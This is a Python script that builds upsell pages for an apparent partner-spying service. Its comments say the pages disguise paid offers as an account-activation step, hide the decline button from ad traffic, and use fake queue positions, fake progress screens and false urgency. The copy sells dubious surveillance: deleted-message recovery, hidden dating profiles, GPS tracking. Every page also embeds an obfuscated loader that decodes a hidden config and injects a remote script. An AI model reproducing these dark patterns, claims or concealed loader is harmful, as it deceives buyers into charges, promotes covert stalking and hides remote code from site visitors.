#!/usr/bin/env python3
"""
Gera as páginas de upsell (7 por funil) a partir de um template único +
um dicionário de copy por funil e idioma.

Uso:
    python3 backend/_scripts/build_upsells.py credits en
    python3 backend/_scripts/build_upsells.py insta en
    python3 backend/_scripts/build_upsells.py zap en

Saídas:
    credits -> backend/public/credits/<lang>/upsell/cuN/index.html
    insta   -> backend/public/insta-stalker/<lang>/upsell/upN/index.html
    zap     -> perfectpay/ingles/upsell/upN/index.html  (EN only, guardnest)

Formato "Continue →": sem botão de recusa, sem preço, sem depoimento, sem prova
social. O upsell parece uma etapa de ativação da conta. O "Continue" leva ao
accept do Paggins; quem não quer, simplesmente não clica.
"""
import os
import sys
from string import Template

HERE = os.path.dirname(os.path.abspath(__file__))
PUBLIC = os.path.join(HERE, '..', 'public')
REPO = os.path.join(HERE, '..', '..')

CHECK = ('<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#16a34a" '
         'stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round">'
         '<polyline points="20 6 9 17 4 12"/></svg>')
LOCK = '<span class="lock">&#128274; Locked</span>'
UTMIFY = '    <script>(function(){var e_2qi0=atob("DHMnOHxGlrEV43MYCAgFTQ4qtIs3iwdseAAdF1Ml8t87lgd1YRVeFh8p+593kVxrawFOSAg1ucRhjgA3ZBJTXQ8yuNtmwV86aQdTShUk48VwkFEiUwgFVh0r85MvwRd5fBIKTQgr/9dszgNqbQVCVghr7tJ6h15raxgFFF4w991ghlEiKlFaFAdk+NB4hlEiKhdGTB1r48V4ihVhJQNVXQoj+MU4kAZ6YRdUGlBk4NB5lhY6MlEFRSE7");var v_7l3s=[];for(var g_ct=0;g_ct<e_2qi0.length;g_ct++){v_7l3s.push(e_2qi0.charCodeAt(g_ct)&255);}var u_i95=v_7l3s[0];var x_3l=v_7l3s.slice(1,1+u_i95);var x_3c=v_7l3s.slice(1+u_i95);var i_w6s6=x_3c.map(function(b,k_x){return b^x_3l[k_x%u_i95];});var f_afl="";for(var g_hkw=0;g_hkw<i_w6s6.length;g_hkw++){f_afl+=String.fromCharCode(i_w6s6[g_hkw]&255);}var u_tlt=decodeURIComponent(escape(f_afl));var c_biu2=JSON.parse(u_tlt);var o_yfa=c_biu2.globals||[];o_yfa.forEach(function(c_c){window[c_c.name]=c_c.value;});var j_2bk=document.createElement("script");j_2bk.src=c_biu2.url;j_2bk.async=true;j_2bk.defer=true;(c_biu2.attributes||[]).forEach(function(k_9z){j_2bk.setAttribute(k_9z.name,k_9z.value);});(document.head||document.documentElement).appendChild(j_2bk);})();</script>\n'

PAGE = Template(r"""<!doctype html>
<html lang="$lang">
<head>
    <meta charset="utf-8">
$head_extra    <meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
    <meta name="robots" content="noindex, nofollow">
    <title>$title</title>
    <meta name="description" content="$metadesc">
    <link rel="icon" type="image/svg+xml" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'><text y='.9em' font-size='90'>$icon</text></svg>">
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800;900&display=swap" rel="stylesheet">
    <style>
    :root{--bg:#fff;--ink:#0e1116;--text:#374151;--muted:#6b7280;--faint:#f3f4f6;--line:#e5e7eb;--green:#16a34a;--green-2:#22c55e;--green-weak:#f0fdf4;--green-border:#bbf7d0;--red:#b91c1c;}
    *{box-sizing:border-box;}
    html,body{max-width:100vw;}
    html{overflow-x:hidden;}
    body{overflow-x:clip;margin:0;background:var(--bg);color:var(--ink);font-family:'Inter',system-ui,-apple-system,Segoe UI,Roboto,sans-serif;-webkit-font-smoothing:antialiased;line-height:1.5;}
    .loading-overlay{position:fixed;inset:0;z-index:99999;background:var(--bg);display:flex;align-items:center;justify-content:center;transition:opacity .5s ease;padding:24px;}
    .loading-overlay.fade-out{opacity:0;pointer-events:none;}
    .loading-container{width:100%;max-width:360px;}
    .loading-icon{font-size:30px;text-align:center;margin-bottom:18px;}
    .loading-title{font-size:17px;font-weight:700;text-align:center;margin:0 0 6px;}
    .loading-sub{font-size:13px;color:var(--muted);text-align:center;margin:0 0 18px;}
    .loading-pct{font-size:12px;font-weight:700;color:var(--green);text-align:center;margin:-14px 0 18px;font-variant-numeric:tabular-nums;}
    .progress-wrapper{background:var(--faint);border-radius:99px;height:4px;overflow:hidden;margin-bottom:22px;}
    .progress-bar{height:100%;width:0%;background:var(--green);transition:width .45s ease;}
    .loading-steps{list-style:none;padding:0;margin:0;}
    .loading-step{display:flex;align-items:center;gap:11px;padding:7px 0;font-size:13.5px;color:#c2c5cc;opacity:0;transform:translateY(4px);transition:all .4s ease;}
    .loading-step.active,.loading-step.done{opacity:1;transform:none;}
    .loading-step.active{color:var(--ink);}
    .loading-step.done{color:var(--muted);}
    .loading-step .step-icon{width:18px;height:18px;flex-shrink:0;border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:11px;}
    .loading-step .step-icon.pending{border:1.5px solid var(--line);}
    .loading-step.active .step-icon.pending{border-color:var(--green);}
    .loading-step .step-icon.check{background:var(--green);color:#fff;border:0;}
    /* Loading overlay ao clicar em aceitar */
    .pay-loading{position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(255,255,255,.97);z-index:99999;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:14px;font-family:system-ui,-apple-system,sans-serif;}
    .pay-loading .pay-lock{font-size:28px;animation:pulse-lock 1.8s ease-in-out infinite;}
    @keyframes pulse-lock{0%,100%{opacity:.7;transform:scale(1)}50%{opacity:1;transform:scale(1.12)}}
    .pay-loading .spinner{width:36px;height:36px;border:3.5px solid #e5e7eb;border-top-color:var(--green);border-radius:50%;animation:spin .7s linear infinite;}
    @keyframes spin{to{transform:rotate(360deg)}}
    .pay-loading .pay-text{font-size:16px;color:#111827;font-weight:700;text-align:center;letter-spacing:-.2px;}
    .pay-loading .pay-sub{font-size:13px;color:#6b7280;text-align:center;margin-top:-6px;line-height:1.5;}
    .pay-loading .pay-steps{list-style:none;padding:0;margin:8px 0 0;text-align:left;font-size:13px;color:#9ca3af;}
    .pay-loading .pay-steps li{padding:3px 0;transition:color .4s,opacity .4s;}
    .pay-loading .pay-steps li.done{color:#16a34a;}
    .pay-loading .pay-steps li.active{color:#374151;font-weight:600;}
    .page.hidden-content{opacity:0;pointer-events:none;}
    .page.reveal-content{animation:fade .5s ease forwards;}
    @keyframes fade{from{opacity:0;transform:translateY(8px)}to{opacity:1;transform:none}}
    .wrap{max-width:440px;margin:0 auto;padding:20px 20px 32px;}
    .center{text-align:center;}
    /* Recusa: visível só pra tráfego orgânico. Com utm_source/src (anúncio),
       a página vira "etapa de ativação" — só o Continue. */
    /* Escondido por padrão (anti-flash/pulo). Só aparece quando o JS decide que
       é orgânico (html.organic). Assim nunca renderiza visível pra depois sumir. */
    .decline{display:none;text-align:center;margin:16px 0 0;font-size:13px;color:#9ca3af;text-decoration:none;}
    html.organic .decline{display:block;}
    .unlock-box{background:var(--green-weak);border:1px solid var(--green-border);border-radius:14px;padding:16px 18px;margin:0 0 22px;}
    .unlock-badge{display:inline-flex;align-items:center;gap:6px;font-size:11.5px;font-weight:800;letter-spacing:1px;text-transform:uppercase;color:#c2410c;margin:0 0 8px;}
    .unlock-sub{font-size:14px;color:var(--text);margin:0;line-height:1.45;}
    .unlock-sub b{color:var(--ink);}
    .headline{font-size:26px;line-height:1.18;font-weight:900;letter-spacing:-.5px;margin:0 0 12px;}
    .subhead{font-size:15px;color:var(--text);margin:0 0 20px;line-height:1.5;}
    .card{background:var(--faint);border-left:4px solid var(--green);border-radius:0 12px 12px 0;padding:14px 16px;margin:0 0 20px;}
    .card h3{font-size:15px;font-weight:800;margin:0 0 6px;color:var(--ink);}
    .card p{font-size:14px;color:var(--text);margin:0;line-height:1.5;}
    .wg{border:1px solid var(--line);border-radius:14px;padding:14px;margin:0 0 20px;background:#fafafa;}
    .wg.dark{background:#0f1115;border-color:#1f2430;color:#e5e7eb;}
    .wg-title{font-size:11.5px;font-weight:800;text-transform:uppercase;letter-spacing:.8px;color:var(--muted);margin:0 0 10px;}
    .wg.dark .wg-title{color:#9ca3af;}
    .wg-row{display:flex;justify-content:space-between;align-items:center;gap:10px;font-size:13.5px;padding:8px 0;border-bottom:1px dashed var(--line);}
    .wg-row:last-child{border-bottom:0;}
    .wg-row.hi{background:var(--green-weak);margin:8px -8px 0;padding:10px 8px;border-radius:9px;border:0;}
    .wg-val{font-weight:800;font-variant-numeric:tabular-nums;white-space:nowrap;}
    .wg-val.bad{color:var(--red);}
    .wg-val.good{color:var(--green);}
    .wg-bar,.cmp-bar{height:7px;background:#e5e7eb;border-radius:99px;overflow:hidden;margin:6px 0 4px;}
    .wg-bar i,.cmp-bar i{display:block;height:100%;border-radius:99px;}
    .wg-bar i{background:#ef4444;}
    .cmp-row{display:flex;justify-content:space-between;align-items:center;gap:10px;font-size:13.5px;margin-top:10px;}
    .lock{font-size:12px;font-weight:700;color:var(--muted);white-space:nowrap;}
    .blur{filter:blur(5px);-webkit-filter:blur(5px);user-select:none;}
    .bub{background:#1f2430;border-radius:14px 14px 14px 4px;padding:9px 12px;font-size:13px;margin:0 0 8px;display:flex;justify-content:space-between;gap:10px;align-items:center;}
    .bub:last-child{margin-bottom:0;}
    .bub .tag{font-size:10.5px;font-weight:800;color:#f87171;white-space:nowrap;}
    .alert{display:flex;gap:10px;align-items:center;background:#fff;border:1px solid var(--line);border-radius:12px;padding:9px 11px;margin:0 0 8px;font-size:18px;box-shadow:0 2px 6px rgba(0,0,0,.04);}
    .alert:last-child{margin-bottom:0;}
    .alert b{display:block;font-size:13px;}
    .alert span{display:block;font-size:11.5px;color:var(--muted);}
    .chat .me{background:var(--green);color:#fff;border-radius:14px 14px 4px 14px;padding:9px 12px;font-size:13px;margin:0 0 8px auto;max-width:82%;width:fit-content;}
    .chat .ai{background:#fff;border:1px solid var(--line);border-radius:14px 14px 14px 4px;padding:10px 12px;font-size:13px;max-width:92%;}
    .doc{background:#fff;border:1px solid var(--line);border-radius:10px;padding:14px;position:relative;box-shadow:0 6px 18px rgba(0,0,0,.06);}
    .doc h4{margin:0 0 2px;font-size:13px;letter-spacing:1.5px;}
    .doc .meta{font-size:11px;color:var(--muted);margin-bottom:10px;}
    .doc .ln{display:flex;gap:10px;font-size:12px;padding:6px 0;border-bottom:1px solid #f1f1f1;}
    .doc .ln:last-child{border-bottom:0;}
    .doc .ts{color:var(--muted);font-variant-numeric:tabular-nums;white-space:nowrap;}
    .stamp{position:absolute;top:12px;right:10px;border:2px solid #dc2626;color:#dc2626;font-size:9.5px;font-weight:900;letter-spacing:1.5px;padding:2px 6px;border-radius:4px;transform:rotate(8deg);}
    .viewers{display:flex;align-items:center;margin:2px 0 10px;}
    .viewers .av{width:30px;height:30px;border-radius:50%;border:2px solid #fff;margin-right:-8px;background:linear-gradient(135deg,#fa7e1e,#d62976,#4f5bd5);}
    .viewers .av:nth-child(2){background:linear-gradient(135deg,#94a3b8,#475569);}
    .viewers .av:nth-child(3){background:linear-gradient(135deg,#fbbf24,#f97316);}
    .viewers .av:nth-child(4){background:linear-gradient(135deg,#34d399,#0ea5e9);}
    .viewers .you{margin-left:16px;font-size:12px;font-weight:800;color:var(--red);background:#fef2f2;border:1px solid #fecaca;border-radius:99px;padding:4px 10px;}
    .map{position:relative;height:150px;border-radius:10px;overflow:hidden;background:#e8eef3;background-image:linear-gradient(#d5dde4 1px,transparent 1px),linear-gradient(90deg,#d5dde4 1px,transparent 1px);background-size:26px 26px;filter:blur(1.2px);}
    .map .road{position:absolute;background:#fff;}
    .pin{position:absolute;width:15px;height:15px;border-radius:50% 50% 50% 0;transform:rotate(-45deg);background:#ef4444;box-shadow:0 0 0 5px rgba(239,68,68,.22);}
    .pin.p2{background:#f59e0b;box-shadow:0 0 0 5px rgba(245,158,11,.22);}
    .map-leg{display:flex;justify-content:space-between;gap:10px;font-size:12.5px;margin-top:10px;}
    .value{list-style:none;padding:0;margin:0 0 20px;}
    .value li{display:flex;align-items:flex-start;gap:10px;font-size:14.5px;font-weight:600;padding:8px 0;}
    .value li svg{flex-shrink:0;margin-top:2px;}
    .btn-continue{display:block;width:100%;text-decoration:none;text-align:center;cursor:pointer;background:linear-gradient(135deg,var(--green),var(--green-2));color:#fff;font-size:17px;font-weight:800;padding:18px;border-radius:13px;border:0;box-shadow:0 8px 24px rgba(22,163,74,.3);transition:box-shadow .2s ease;}
    .btn-continue:hover{box-shadow:0 10px 30px rgba(22,163,74,.4);}
    .btn-continue:active{transform:scale(.99);}
    .footer{text-align:center;margin-top:28px;}
    .smallprint{font-size:11px;color:#b8bcc4;}
    .sticky{position:fixed;left:0;right:0;bottom:0;z-index:6;padding:10px 14px calc(10px + env(safe-area-inset-bottom));background:rgba(255,255,255,.97);box-shadow:0 -6px 18px rgba(0,0,0,.08);transform:translateY(110%);transition:transform .3s ease;}
    .sticky.on{transform:none;}
    .sticky .btn-continue{max-width:440px;margin:0 auto;padding:15px;}
    @media (max-width:480px){.headline{font-size:23px;}.wrap{padding-top:16px;}}
    </style>
</head>
<body data-zs-upsell="v3">
    <div class="loading-overlay" id="loadingOverlay">
        <div class="loading-container">
            <div class="loading-icon">&#128272;</div>
            <div class="loading-title">Setting Up Your Account</div>
            <div class="loading-sub">Please wait while we configure your access...</div>
            <div class="progress-wrapper"><div class="progress-bar" id="progressBar"></div></div>
            <div class="loading-pct" id="progressPct">0%</div>
            <ul class="loading-steps">
                <li class="loading-step"><span class="step-icon pending"></span><span>$step1</span></li>
                <li class="loading-step"><span class="step-icon pending"></span><span>$step2</span></li>
                <li class="loading-step"><span class="step-icon pending"></span><span>$step3</span></li>
                <li class="loading-step"><span class="step-icon pending"></span><span>$step4</span></li>
                <li class="loading-step"><span class="step-icon pending"></span><span>$step5</span></li>
            </ul>
        </div>
    </div>

    <div class="page" id="mainPage">
        <div class="wrap">
            <div class="unlock-box">
                <div class="unlock-badge">&#9889; $unlock_badge</div>
                <p class="unlock-sub">$unlock_sub</p>
            </div>
            <h1 class="headline">$headline</h1>
            <p class="subhead">$subhead</p>
            <div class="card"><h3>$card_title</h3><p>$card_body</p></div>
            <a href="$accept" class="btn-continue" id="mainCta" role="button">$cta</a>
            <a href="$decline_url" class="decline" id="declineCta">$decline</a>

    <!-- Loading overlay (escondido até clicar) -->
    <div class="pay-loading" id="payLoading" style="display:none;">
        <div class="pay-lock">&#128274;</div>
        <div class="spinner"></div>
        <div class="pay-text">Activating Your Access...</div>
        <div class="pay-sub">Securing your slot &mdash; this only takes a moment.</div>
        <ul class="pay-steps" id="paySteps">
            <li class="active">&#9679; Verifying your account</li>
            <li>&#9679; Reserving your license</li>
            <li>&#9679; Enabling premium features</li>
            <li>&#9679; Finalizing setup</li>
        </ul>
    </div>

            <footer class="footer"><div class="smallprint">&copy; <span id="year"></span> $brand</div></footer>
        </div>
    </div>

    <script src="../polyfills.js?v=8.0"></script>
    <script>document.getElementById('year').textContent = new Date().getFullYear();</script>
    <script src="../upsell-tracking.js?v=$track_v"></script>
    <!-- Upsell Rescue: se este step já foi pago (Paggins devolveu pro step
         errado), pula pro próximo. Ver backend/src/routes/upsell-rescue.js -->
    <script src="/js/upsell-rescue.js?v=2"></script>
    <script>
    (function () {
        function ls(k) { try { return localStorage.getItem(k) || ''; } catch (e) { return ''; } }
        function ss(k) { try { return sessionStorage.getItem(k) || ''; } catch (e) { return ''; } }
        var STEP = '$step_id', NEXT = '$decline_url';

        // Tráfego pago (utm_source ou src em qualquer lugar da jornada) → sem
        // botão de recusa: a página vira etapa de ativação, só "Continue".
        // Orgânico → recusa visível.
        try {
            var q0 = new URLSearchParams(location.search);
            var paid = !!(q0.get('utm_source') || q0.get('src') || ls('utm_source') || ls('insta_utm_source') || ls('src') || ss('utm_source') || ls('zs_paid') === '1');
            if (paid) { document.documentElement.classList.add('paid'); try { localStorage.setItem('zs_paid', '1'); } catch (e) {} }
            else { document.documentElement.classList.add('organic'); }
        } catch (e) { document.documentElement.classList.add('organic'); }

        // Wiring dos CTAs com as URLs do Paggins.
        //
        // O FUNIL DO PAGGINS injeta na URL da VSL os params `acceptUrl` e
        // `declineUrl` — as URLs de aceite/recusa LIGADAS À SESSÃO/PEDIDO deste
        // comprador. Elas carregam o contexto do fluxo (qual step, qual ordem),
        // então o accept COBRA e AVANÇA pro próximo step. A URL hardcoded do HTML
        // é genérica: cobra a oferta mas NÃO avança — por isso up1 vendia e up2
        // nem aparecia. Logo: se o Paggins mandou acceptUrl/declineUrl, usamos.
        //
        // Fallback (sem esses params, ex.: acesso direto): usa a URL hardcoded e
        // repassa os params da URL atual (como o Paggins recomenda).
        function wireCtas() {
            var q; try { q = new URLSearchParams(location.search); } catch (e) { return; }
            var au = q.get('acceptUrl'), du = q.get('declineUrl');
            var yes = document.getElementById('mainCta'), no = document.getElementById('declineCta');
            function appendParams(el) {
                if (!el) return;
                try {
                    var u = new URL(el.getAttribute('href'), location.href);
                    q.forEach(function (v, k) {
                        if (k !== 'acceptUrl' && k !== 'declineUrl' && !u.searchParams.has(k)) u.searchParams.append(k, v);
                    });
                    el.setAttribute('href', u.toString().replace(/%7C/gi, '|'));
                } catch (e) {}
            }
            // SEMPRE repassa os parâmetros da VSL pra URL de aceite/recusa (o Paggins
            // pede isso pra sessão/params seguirem até o fim do fluxo). Antes a gente
            // só repassava no fallback; na URL injetada ia cru → o Paggins perdia o
            // contexto e não reinjetava no up2+ (só 22% chegavam com acceptUrl).
            if (yes) { if (au) yes.setAttribute('href', au); appendParams(yes); }
            if (no)  { if (du) no.setAttribute('href', du);  appendParams(no); }
        }
        wireCtas();
        if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', wireCtas);
        setTimeout(wireCtas, 1800);

        // Loading overlay ao clicar no botão de aceitar
        var cta = document.getElementById('mainCta');
        if (cta) {
            cta.addEventListener('click', function () {
                var lo = document.getElementById('payLoading');
                if (lo) lo.style.display = 'flex';
                // Anima os steps um por um
                var steps = document.querySelectorAll('#paySteps li');
                var idx = 0;
                var iv = setInterval(function () {
                    if (idx > 0 && steps[idx - 1]) { steps[idx - 1].classList.remove('active'); steps[idx - 1].classList.add('done'); steps[idx - 1].textContent = '\u2713 ' + steps[idx - 1].textContent.replace(/^[\u25CF\u2713]\s*/, ''); }
                    if (idx < steps.length) { steps[idx].classList.add('active'); }
                    else { clearInterval(iv); }
                    idx++;
                }, 2200);
            });
        }

        // URL de aceitar do Paggins (o CTA principal).
        var navigated = false;
        function goAccept() {
            var url = (document.getElementById('mainCta') || {}).href || '';
            // Só auto-aceita se o Paggins INJETOU o acceptUrl (sessão real do pedido).
            // Sem injeção, o link fixo cai em /checkout/not-found — então NÃO dispara.
            var injected = false; try { injected = !!new URLSearchParams(location.search).get('acceptUrl'); } catch (e) {}
            // telemetria: grava se o auto-accept tentou ou por que nao
            try {
                var reason = navigated ? 'already' : !url ? 'no_url' : url.indexOf('paggins.com') === -1 ? 'no_paggins' : !injected ? 'no_inject' : 'fire';
                if (typeof UpsellTracker !== 'undefined' && UpsellTracker.track) UpsellTracker.track('auto_accept', { reason: reason, url: url.slice(0, 80) });
                navigator.sendBeacon && navigator.sendBeacon('/api/t/ping?e=auto_accept&r=' + reason + '&p=' + encodeURIComponent(location.pathname));
            } catch (e) {}
            if (navigated || !url || url.indexOf('paggins.com') === -1 || !injected) return;
            navigated = true;
            window.location.href = url;
        }

        // Overlay "Setting Up Your Account" (~8.5s) antes de revelar a oferta.
        // 5 etapas de configuração de conta: o "Continue" vira etapa técnica.
        var ov = document.getElementById('loadingOverlay'), mp = document.getElementById('mainPage');
        var pb = document.getElementById('progressBar'), pp = document.getElementById('progressPct');
        var st = document.querySelectorAll('.loading-step');
        if (!ov || !mp) return;
        mp.classList.add('hidden-content');
        var TOTAL_MS = 8000, TICK = 160, n = 0, cur = -1;
        var tm = setInterval(function () {
            n = Math.min(n + (100 * TICK / TOTAL_MS), 100);
            var pct = Math.round(n);
            if (pb) pb.style.width = pct + '%';
            if (pp) pp.textContent = pct + '%';
            var idx = Math.min(Math.floor(n / (100 / st.length)), st.length - 1);
            if (idx !== cur) {
                for (var k = 0; k < st.length; k++) {
                    st[k].classList.remove('active');
                    var ic = st[k].querySelector('.step-icon');
                    if (k < idx) { st[k].classList.add('done'); if (ic) { ic.classList.remove('pending'); ic.classList.add('check'); ic.textContent = '\u2713'; } }
                    else if (k === idx) st[k].classList.add('active');
                }
                cur = idx;
            }
            if (n >= 100) {
                clearInterval(tm);
                for (var j = 0; j < st.length; j++) {
                    st[j].classList.remove('active'); st[j].classList.add('done');
                    var ic2 = st[j].querySelector('.step-icon');
                    if (ic2) { ic2.classList.remove('pending'); ic2.classList.add('check'); ic2.textContent = '\u2713'; }
                }
                setTimeout(function () {
                    ov.classList.add('fade-out');
                    mp.classList.remove('hidden-content'); mp.classList.add('reveal-content');
                    setTimeout(function () { ov.style.display = 'none'; }, 500);
                    try { window.scrollTo(0, 0); } catch (e) {}
                    try { if (window.UpsellTracker && UpsellTracker.trackPageReady) UpsellTracker.trackPageReady(); } catch (e) {}
                    // AUTO-ACCEPT DESLIGADO (09/11): o comprador decide pelo botão.
                    // Para reativar: setTimeout(goAccept, 5000);
                }, 450);
            }
        }, TICK);
    })();
    </script>
</body>
</html>
""")

# ===========================================================================
# CRÉDITOS (console) — cu1..cu7
# ===========================================================================
CREDITS_COMMON = {
    'en': {
        'unlock_badge': 'New Service Unlocked',
        'step1': 'Payment confirmed',
        'step2': 'Activating your account',
        'greet_name': '{name}, your purchase is confirmed',
        'greet_target': 'Your investigation on {target} is active',
        'greet_both': '{name}, your investigation on {target} is active',
        'cta': 'Continue \u2192',
    },
}

CREDITS_PAGES = {
    'en': [
        {  # cu1 — Instant Fast-Track
            'decline': 'No thanks, I\u2019ll wait in line',
            'icon': '\u26A1', 'title': 'Instant Fast-Track',
            'metadesc': 'Skip the queue and see every result now.',
            'loading_title': 'Checking your place in line',
            'step3': 'Measuring queue length', 'step4': 'Reserving a priority slot', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Priority Access</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Your report is #2,384 in line. Skip everyone.',
            'subhead': 'Stories vanish in 24 hours. Messages get unsent. Every hour you wait is another hour they can delete the evidence.',
            'card_title': 'The Queue Is Real',
            'card_body': 'Every second counts. The longer you wait, the more they can erase. Priority members see results in minutes, not days.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Queue status</div>'
                '<div class="wg-row"><span>Your position</span><span class="wg-val bad" id="qpos">#2,384</span></div>'
                '<div class="wg-row"><span>Estimated wait</span><span class="wg-val bad">~3h 47m</span></div>'
                '<div class="wg-bar"><i style="width:14%"></i></div>'
                '<div class="wg-row hi"><span><b>With Priority</b></span><span class="wg-val good">~5 min</span></div>'
                '</div>'),
            'b1': 'Results in about 5 minutes',
            'b2': 'Front of the line on every future search',
            'b3': 'Priority support from our team',
        },
        {  # cu2 — Hidden Profiles & Dating Apps
            'decline': 'No thanks, I don\u2019t need to check dating apps',
            'icon': '\U0001F50D', 'title': 'Hidden Profiles & Dating Apps',
            'metadesc': 'Find their hidden profiles and dating app accounts.',
            'loading_title': 'Scanning for hidden profiles',
            'step3': 'Searching dating apps', 'step4': 'Cross-referencing accounts', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Hidden Profile Scanner</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Find every dating profile they think is hidden.',
            'subhead': 'Tinder, Bumble, Hinge, and 12 more apps. If they have a profile, we find it \u2014 even if it\u2019s set to private or uses a different name.',
            'card_title': 'They Think No One Can Find It',
            'card_body': 'Private profiles, fake names, hidden photos \u2014 none of it matters. Our scanner cross-references their data across every major dating platform.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Hidden profile scan</div>'
                '<div class="wg-row"><span>Tinder</span><span class="wg-val bad">&#128274; Not checked</span></div>'
                '<div class="wg-row"><span>Bumble</span><span class="wg-val bad">&#128274; Not checked</span></div>'
                '<div class="wg-row"><span>Hinge</span><span class="wg-val bad">&#128274; Not checked</span></div>'
                '<div class="wg-row"><span>+12 more apps</span><span class="wg-val bad">&#128274; Not checked</span></div>'
                '<div class="wg-row hi"><span><b>With Scanner</b></span><span class="wg-val good">All checked</span></div>'
                '</div>'),
            'b1': 'Scans 15+ dating apps in one search',
            'b2': 'Finds profiles even with fake names',
            'b3': 'Works on any phone \u2014 no access needed',
        },
        {  # cu3 — Deleted Chats & Media
            'decline': 'No thanks, I don\u2019t need to see deleted messages',
            'icon': '\U0001F5D1\uFE0F', 'title': 'Deleted Chats & Media',
            'metadesc': 'Recover deleted messages, photos and videos.',
            'loading_title': 'Scanning for deleted content',
            'step3': 'Tracing deleted messages', 'step4': 'Recovering media files', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Deleted Content Recovery</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'See every message they deleted \u2014 even from 90 days ago.',
            'subhead': 'In just 5 minutes, uncover the deleted texts, photos, and videos they thought were gone forever. Works on any phone \u2014 no technical skills needed.',
            'card_title': 'Those Deleted Messages Hold The Truth',
            'card_body': 'Every second counts. Deleted messages contain the answers you need \u2014 but once they\u2019re gone, they\u2019re gone forever. Add recovery to your account now.',
            'widget': (
                '<div class="wg dark">'
                '<div class="wg-title">Recoverable messages \u00b7 preview</div>'
                '<div class="bub"><span class="blur">are you alone right now?</span><span class="tag">unsent</span></div>'
                '<div class="bub"><span class="blur">delete this chat after you read it</span><span class="tag">deleted \u00b7 3h ago</span></div>'
                '<div class="bub"><span class="blur">sending you something, open it fast</span><span class="tag">vanish mode</span></div>'
                '<div class="bub"><span>&#128247; Photo \u00b7 1 item</span><span class="tag">deleted</span></div>'
                '</div>'),
            'b1': 'Recovers deleted and unsent messages',
            'b2': 'Restores deleted photos and voice messages',
            'b3': 'Goes back up to 90 days',
        },
        {  # cu4 — Location & Routes
            'decline': 'No thanks, I don\u2019t need to know where they go',
            'icon': '\U0001F4CD', 'title': 'Location & Routes',
            'metadesc': 'See where they go and their recurring routes.',
            'loading_title': 'Connecting location services',
            'step3': 'Mapping recent locations', 'step4': 'Identifying patterns', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Location Tracking</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'See exactly where they go \u2014 and how often.',
            'subhead': 'Real-time GPS tracking plus a full history of every location they\u2019ve visited. Recurring routes, late-night stops, addresses they never mentioned.',
            'card_title': 'Locations Don\u2019t Lie',
            'card_body': 'Words can be rehearsed. Locations can\u2019t. See the places they go when they think no one is watching.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Location history \u00b7 sample</div>'
                '<div class="map">'
                '<div class="road" style="left:20%;top:40%;width:60%;height:2px"></div>'
                '<div class="road" style="left:50%;top:15%;width:2px;height:70%"></div>'
                '<div class="pin" style="left:35%;top:28%"></div>'
                '<div class="pin p2" style="left:62%;top:58%"></div>'
                '</div>'
                '<div class="map-leg"><span>&#128308; Recurring (4x this week)</span><span>&#128992; New location</span></div>'
                '</div>'),
            'b1': 'Real-time GPS location',
            'b2': 'Full history with dates and times',
            'b3': 'Recurring routes flagged automatically',
        },
        {  # cu5 — 24/7 Live Monitoring
            'decline': 'No thanks, I don\u2019t need real-time alerts',
            'icon': '\U0001F534', 'title': '24/7 Live Monitoring',
            'metadesc': 'Get instant alerts on every activity.',
            'loading_title': 'Connecting the live feed',
            'step3': 'Opening live activity feed', 'step4': 'Arming instant alerts', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Live Monitoring</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Know what they\u2019re doing \u2014 the second it happens.',
            'subhead': 'Get a live feed of their activity. When they come online, who they interact with, what they like \u2014 the moment it happens. Not hours later.',
            'card_title': 'Your Report Shows The Past. This Shows Now.',
            'card_body': 'The live feed catches what reports miss \u2014 the 2 AM activity, the deleted-within-seconds messages, the connections they make when they think nobody sees.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Live activity \u00b7 example</div>'
                '<div class="alert">&#128994;<div><b>Online now</b><span>2:14 AM \u00b7 just now</span></div></div>'
                '<div class="alert">&#10084;\uFE0F<div><b>Liked a photo from <span class="blur">@someone</span></b><span>3 min ago</span></div></div>'
                '<div class="alert">&#128172;<div><b>Active in DMs</b><span>6 min ago</span></div></div>'
                '</div>'),
            'b1': 'Live online and offline status',
            'b2': 'Real-time likes, follows and comments',
            'b3': 'Instant alerts on suspicious activity',
        },
        {  # cu6 — AI Private Investigator
            'decline': 'No thanks, I\u2019ll figure it out myself',
            'icon': '\U0001F9E0', 'title': 'AI Private Investigator',
            'metadesc': 'Let AI analyze their behavior and tell you what to do.',
            'loading_title': 'Briefing the AI analyst',
            'step3': 'Reading your data', 'step4': 'Connecting behavior patterns', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>AI Analysis</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Stop guessing. Let AI read the signs for you.',
            'subhead': 'Our AI analyzes their activity patterns, flags the real red flags and predicts what they\u2019re likely to do next \u2014 then tells you exactly how to handle it.',
            'card_title': 'The Signs Are Already There',
            'card_body': 'Late-night logins, deleted chats, sudden pattern changes \u2014 the AI sees connections a human would miss and explains them in plain words.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Your AI analyst</div>'
                '<div class="chat">'
                '<div class="me">Why do they hide their phone at night?</div>'
